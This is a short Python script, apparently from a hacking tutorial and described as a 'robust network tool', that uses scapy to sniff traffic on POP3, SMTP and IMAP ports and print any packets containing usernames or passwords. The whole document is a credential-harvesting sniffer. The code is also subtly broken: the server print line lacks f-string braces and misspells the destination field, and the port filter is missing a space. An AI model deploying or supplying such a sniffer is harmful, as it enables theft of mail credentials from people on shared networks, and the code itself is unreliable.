# building robust network tool
from scapy.all import*

def packet_callback(packet):
    if packet[TCP].payload:
        mail_packet = str(packet[TCP].payload)
        if"user" in mail_packet.lower() or "pass" in mail_packet.lower():
            print(f"[+]Server:[packet[IP].dist]")
            print(f"[+]{packet[TCP].payload}")

# sniff for packets in network
sniff(filter = "tcp port 110 or tcp port 25or tcp port 143", prn = packet_callback, store = 0)
